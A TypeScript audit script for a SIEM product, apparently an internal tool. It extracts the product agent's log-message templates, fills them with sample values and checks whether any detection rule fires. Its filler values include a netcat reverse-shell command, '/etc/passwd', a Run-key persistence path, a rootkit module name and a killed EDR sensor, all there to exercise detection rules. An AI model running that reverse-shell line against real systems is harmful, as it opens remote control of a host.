/**
 * Does ANY shipped rule fire on the telemetry OUR OWN agent produces?
 *
 * The rule-vocabulary audit answers this for third-party log sources. It is the
 * wrong question for a deployment that cannot collect from those sources. The
 * ExSIEM agent is the telemetry an operator will actually have, and a module
 * that ships, runs, and produces events no rule reacts to is doing work nobody
 * ever sees — the same "coverage on paper" failure, one layer in.
 *
 * Method: take the message templates the agent emits (extracted from the source,
 * not invented), fill their interpolations with realistic values, and run every
 * enabled rule against the result. A module with ZERO matching rules is reported.
 *
 * A zero is a CANDIDATE, not a proven gap: some modules exist to feed the asset
 * inventory or UEBA rather than to trigger a rule, and a rule may key on the
 * structured category/action rather than the message. Confirm before acting.
 *
 * Usage: npx tsx tools/audit-agent-rule-coverage.ts
 */
if (!process.env.SESSION_SECRET) process.env.SESSION_SECRET = "x".repeat(48);
if (!process.env.FIELD_ENCRYPTION_KEY) process.env.FIELD_ENCRYPTION_KEY = "x".repeat(64);
process.env.EXSIEM_OFFLINE = process.env.EXSIEM_OFFLINE || "true";

import { readFileSync, readdirSync } from "fs";
import { join } from "path";

const AGENT_DIR = join(process.cwd(), "agent");

/**
 * Choose a realistic value for one `${...}` expression, keyed on what the
 * expression MENTIONS. Substitutions are ordered most-specific first: `targetComm`
 * contains "comm", and `raddr` contains "addr", so a loose earlier rule would
 * swallow them.
 */
function fillerFor(expr: string): string {
  const e = expr.toLowerCase();
  // A ternary whose branches are literal text is not a value slot — it is prose
  // the message really does emit. Prefer the truthy branch so the interesting
  // half of the message survives (" (possible defense evasion / agent tamper)"),
  // because that is the half a rule would key on.
  // fill(), not the raw branch: the branch is a template literal in its own
  // right and may carry `${...}` slots of its own.
  const tern = /^[^?]*\?\s*(['"`])((?:(?!\1)[\s\S])*)\1\s*:/.exec(expr);
  if (tern) return fill(tern[2]);
  if (/sig(nal)?name|\bsigname\b/.test(e)) return "SIGKILL";
  if (/targetcomm/.test(e)) return "falcon-sensor";
  if (/\bcomm\b|\bexe\b|\bimage\b|\bprocess\b|\bbin\b|\bproc\b/.test(e)) return "/usr/bin/nc";
  if (/\bcmd\b|command|cmdline/.test(e)) return "nc -e /bin/bash 10.0.0.5 4444";
  if (/\bkey\b|registry|reg_/.test(e)) return "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run";
  if (/module|\bmod\b/.test(e)) return "rootkit_lkm";
  if (/path|\bfile\b|mount/.test(e)) return "/etc/passwd";
  if (/\bhash\b|sha\d*|md5/.test(e)) return "9b74c9897bac770ffc029102a200c5de2a3d4e5f60718293a4b5c6d7e8f90112";
  if (/domain|\bdns\b|query|fqdn/.test(e)) return "evil.example.test";
  if (/raddr|laddr|\baddr\b|\bip\b/.test(e)) return "203.0.113.7";
  if (/rport|lport|port/.test(e)) return "4444";
  if (/\buid\b|user|account|owner/.test(e)) return "root";
  if (/host|node|agent(name|id)?/.test(e)) return "web01";
  if (/\bpid\b|target/.test(e)) return "1337";
  if (/\bcode\b|\bn\b|count|total|cap/.test(e)) return "3";
  return "x";
}

/**
 * Expand a template literal's `${...}` slots, brace-matching rather than
 * regex-matching.
 *
 * WHY NOT A REGEX. The previous `\$\{[^}]*\}` stopped at the FIRST `}`, so a
 * nested slot like `${cmd ? ` — ${clip(cmd, 200)}` : ""}` was cut in half and
 * the remainder left as literal `: ""}` inside the message. Combined with the
 * extractor truncating at the `"` inside `${comm || "pid " + pid}`, every one of
 * the fifteen kernel-telemetry messages was tested as a fragment ending in
 * `${comm || ` — a string no rule could ever match. The tool then reported 14 of
 * 15 as uncovered. That is a harness artifact presented as a product gap, which
 * is worse than no report at all.
 */
function fill(t: string): string {
  let out = "";
  for (let i = 0; i < t.length; ) {
    const start = t.indexOf("${", i);
    if (start < 0) { out += t.slice(i); break; }
    out += t.slice(i, start);
    let depth = 0, j = start + 1;
    for (; j < t.length; j++) {
      const c = t[j];
      if (c === "`" || c === '"' || c === "'") { j = skipString(t, j); continue; }
      if (c === "{") depth++;
      else if (c === "}") { depth--; if (depth === 0) break; }
    }
    if (j >= t.length) { out += t.slice(start); break; } // unbalanced — leave as-is
    out += fillerFor(fill(t.slice(start + 2, j))); // inner slots first
    i = j + 1;
  }
  return out;
}

/** Index of the closing quote for the string literal starting at `i`. */
function skipString(s: string, i: number): number {
  const q = s[i];
  for (let j = i + 1; j < s.length; j++) {
    if (s[j] === "\\") { j++; continue; }
    if (s[j] === "$" && q === "`" && s[j + 1] === "{") { // nested template slot
      let d = 0;
      for (j = j + 1; j < s.length; j++) {
        if (s[j] === "{") d++;
        else if (s[j] === "}") { d--; if (d === 0) break; }
      }
      continue;
    }
    if (s[j] === q) return j;
  }
  return s.length;
}

/**
 * Read one string/template literal starting at `i` (which must be its opening
 * quote) and return the raw contents plus the index just past the close.
 */
function readLiteral(src: string, i: number): { body: string; end: number } {
  const close = skipString(src, i);
  return { body: src.slice(i + 1, close), end: close + 1 };
}

/**
 * Read the whole `message:` VALUE expression — up to the comma that ends the
 * property — respecting strings and nesting.
 */
function readExpression(src: string, i: number): string {
  let depth = 0;
  for (let j = i; j < src.length; j++) {
    const c = src[j];
    if (c === "`" || c === '"' || c === "'") { j = skipString(src, j); continue; }
    if (c === "(" || c === "[" || c === "{") depth++;
    else if (c === ")" || c === "]" || c === "}") { if (depth === 0) return src.slice(i, j); depth--; }
    else if (c === "," && depth === 0) return src.slice(i, j);
    else if (c === "\n" && depth === 0 && /^\s*\w+:/.test(src.slice(j + 1, j + 40))) return src.slice(i, j);
  }
  return src.slice(i);
}

/** Split an expression on `+` operators at nesting depth 0. */
function splitTopLevelPlus(expr: string): string[] {
  const parts: string[] = [];
  let depth = 0, start = 0;
  for (let j = 0; j < expr.length; j++) {
    const c = expr[j];
    if (c === "`" || c === '"' || c === "'") { j = skipString(expr, j); continue; }
    if (c === "(" || c === "[" || c === "{") depth++;
    else if (c === ")" || c === "]" || c === "}") depth--;
    else if (c === "+" && depth === 0) { parts.push(expr.slice(start, j)); start = j + 1; }
  }
  parts.push(expr.slice(start));
  return parts.map((p) => p.trim()).filter(Boolean);
}

/**
 * The possible texts one operand can contribute.
 *
 * A ternary whose branches are literals contributes BOTH, because the two
 * branches are two different things the operator will see and a rule may need
 * to treat them differently. The self-protection stop-signal message is exactly
 * that case: the base literal ends at "stop signal", and a suffix concatenated
 * OUTSIDE the template chooses between " (managed / expected stop)" and
 * " — UNEXPECTED, possible tamper". Reading only the literal loses the very
 * word — UNEXPECTED — that separates a routine `systemctl restart` from
 * someone killing the agent.
 */
function operandVariants(op: string): string[] {
  const t = op.trim().replace(/^\((.*)\)$/s, "$1").trim();
  if (/^[`"']/.test(t)) return [fill(readLiteral(t, 0).body)];
  // cond ? <branch> : <branch>, where either branch may itself be a ternary —
  // agent/exsiem-agent.js nests them (completed ? " (N rows)" : (error ? ": E" : "")).
  // Recursing is what keeps a nested branch's own `${...}` slots expanded; the
  // flat version returned the inner literal verbatim and control 2 caught it.
  const q = indexAtDepth0(t, "?");
  if (q > 0) {
    const c = indexAtDepth0(t, ":", q + 1);
    if (c > q) return [...operandVariants(t.slice(q + 1, c)), ...operandVariants(t.slice(c + 1))];
  }
  return [fillerFor(t)];
}

function indexAtDepth0(s: string, ch: string, from = 0): number {
  let depth = 0;
  for (let j = from; j < s.length; j++) {
    const c = s[j];
    if (c === "`" || c === '"' || c === "'") { j = skipString(s, j); continue; }
    if (c === "(" || c === "[" || c === "{") depth++;
    else if (c === ")" || c === "]" || c === "}") depth--;
    else if (c === ch && depth === 0) return j;
  }
  return -1;
}

const MAX_VARIANTS = 4;

/** Message templates, read out of the agent source rather than hand-written. */
export function templates(): Array<{ module: string; text: string }> {
  const out: Array<{ module: string; text: string }> = [];
  for (const f of readdirSync(AGENT_DIR).filter((n) => n.startsWith("exsiem-") && n.endsWith(".js"))) {
    const src = readFileSync(join(AGENT_DIR, f), "utf8");
    const seen = new Set<string>();
    for (const m of src.matchAll(/message:\s*(?=[`"'])/g)) {
      const expr = readExpression(src, m.index! + m[0].length);
      if (expr.length > 1200) continue;
      let combos: string[] = [""];
      for (const op of splitTopLevelPlus(expr)) {
        const vs = operandVariants(op);
        const next: string[] = [];
        for (const base of combos) for (const v of vs) next.push(base + v);
        combos = next.length > MAX_VARIANTS ? next.slice(0, MAX_VARIANTS) : next;
      }
      for (const raw of combos) {
        const t = raw.replace(/\s+/g, " ").trim();
        if (t.length < 12 || t.length > 400) continue;
        if (seen.has(t.slice(0, 60))) continue;
        seen.add(t.slice(0, 60));
        out.push({ module: f.replace(/\.js$/, ""), text: t });
      }
    }
  }
  return out;
}

async function main(): Promise<void> {
  const rp: any = await import("../server/realtimePipeline");
  if (!(await rp.ensureRulesLoaded?.(60_000))) {
    console.log("❌ rules did not load — is the DB seeded and DATABASE_URL set?");
    process.exit(1);
  }
  // ── Control: prove the matcher works before trusting any zero ────────────
  // A message that is known to match shipped rules. If this scores zero the
  // harness is broken and every result below is meaningless, so stop rather than
  // print a table of zeros that reads like a product finding.
  const control = rp._fullScanMatchIds({
    message: "[550] Integrity checksum changed. file=/etc/passwd event=modified owner=root",
    tenantId: "default",
  });
  if (!control || control.size === 0) {
    console.log("❌ control message matched 0 rules — the matcher or rule set is not working.");
    console.log("   Refusing to report coverage: a uniform zero here is a harness fault, not a gap.");
    process.exit(1);
  }

  const tmpl = templates();

  // ── Control 2: the extracted messages must be WHOLE ──────────────────────
  // A truncated template is a string no rule can match, and it lands in the
  // report as a gap. The first version of this tool cut every message at the
  // quote inside `${comm || "pid " + pid}` and duly reported 14 of 15 kernel
  // messages uncovered — an artifact of its own extractor. Any residue of an
  // unexpanded expression means the reader is wrong; say so instead of counting
  // it.
  const malformed = tmpl.filter((t) => /\$\{|\|\|\s*$|\?\s*$|`/.test(t.text));
  if (malformed.length > 0) {
    console.log(`❌ ${malformed.length} extracted message(s) are truncated or still hold an unexpanded expression.`);
    for (const m of malformed.slice(0, 8)) console.log(`   ${m.module}: ${m.text.slice(0, 110)}`);
    console.log("   Refusing to report coverage: these can never match, and would be filed as gaps.");
    process.exit(1);
  }

  console.log("\n═══════════════════════════════════════════════════════════════");
  console.log("  Does any rule fire on OUR OWN agent's telemetry?");
  console.log("═══════════════════════════════════════════════════════════════");
  console.log(`  message templates : ${tmpl.length} (extracted from agent/ source, all fully expanded)`);

  const byModule = new Map<string, { total: number; covered: number; uncovered: string[] }>();
  for (const t of tmpl) {
    const entry = byModule.get(t.module) ?? { total: 0, covered: 0, uncovered: [] };
    entry.total++;
    // _fullScanMatchIds returns a SET. An earlier version of this tool read
    // `.length`, which is undefined on a Set, so every template scored zero and
    // the report claimed no rule reacts to any agent telemetry at all. A uniform
    // zero across every module is the signature of a broken harness, not a
    // finding — which is why the control below exists.
    const ids: Set<string> = rp._fullScanMatchIds({ message: t.text, tenantId: "default" });
    if (ids.size > 0) entry.covered++;
    else entry.uncovered.push(t.text.slice(0, 96));
    byModule.set(t.module, entry);
  }

  const rows = [...byModule.entries()].sort((a, b) => a[1].covered - b[1].covered);
  let silentModules = 0;
  console.log("");
  for (const [mod, e] of rows) {
    const flag = e.covered === 0 ? "  ← NO rule reacts to anything this module emits" : "";
    if (e.covered === 0) silentModules++;
    console.log(`  ${mod.padEnd(26)} ${String(e.covered).padStart(2)}/${e.total} templates matched${flag}`);
  }

  const totalTemplates = rows.reduce((n, [, e]) => n + e.total, 0);
  const totalUncovered = rows.reduce((n, [, e]) => n + e.uncovered.length, 0);

  console.log("\n───────────────────────────────────────────────────────────────");
  console.log(`  modules whose telemetry triggers NOTHING: ${silentModules} of ${rows.length}`);
  console.log(`  individual messages no rule reacts to  : ${totalUncovered} of ${totalTemplates}`);
  console.log("───────────────────────────────────────────────────────────────");

  // Every uncovered message, not just those from all-zero modules. A module
  // scoring 1/15 is not "covered" — it has fourteen blind spots, and the earlier
  // module-level view hid them behind a non-zero count. The per-message list is
  // the actionable unit: each line is one thing the agent can see and no rule
  // reacts to.
  for (const [mod, e] of rows) {
    if (e.uncovered.length === 0) continue;
    console.log(`\n  · ${mod}  (${e.uncovered.length} of ${e.total} uncovered)`);
    for (const u of e.uncovered) console.log(`      ${u}`);
  }
  console.log("\n  A zero is a CANDIDATE, not a proven gap: some modules feed asset");
  console.log("  inventory or UEBA rather than a rule, and a rule may key on the");
  console.log("  structured category/action rather than the message text.");
  process.exit(0);
}

// Only when run directly. tests/agent-telemetry-rules.test.ts imports templates()
// so it asserts against the wording the agent REALLY emits, read from agent/ at
// test time — a hand-copied string in the test would keep passing after someone
// rewords the agent and the rule stopped matching.
const _invokedDirectly =
  typeof process.argv[1] === "string" && import.meta.url.endsWith(process.argv[1].replace(/^.*?(?=\/tools\/)/, ""));
if (_invokedDirectly) main().catch((e) => { console.error(e); process.exit(1); });
